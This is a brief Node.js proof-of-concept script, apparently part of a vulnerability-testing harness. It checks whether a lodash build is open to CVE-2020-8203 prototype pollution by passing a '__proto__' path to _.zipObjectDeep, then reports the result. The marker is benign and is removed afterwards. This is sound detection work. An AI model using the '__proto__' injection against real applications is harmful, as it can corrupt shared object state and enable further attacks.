// CVE-2020-8203: path strings reaching Object.prototype through _.zipObjectDeep.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const _ = require(path.resolve(root, process.env.ATHAR_ENTRY || "lodash.js"));

delete Object.prototype.atharZip;
_.zipObjectDeep(["__proto__.atharZip"], ["yes"]);
const triggered = {}.atharZip === "yes";
delete Object.prototype.atharZip;

process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered ? "__proto__ path polluted Object.prototype" : "__proto__ path was blocked",
}) + "\n");
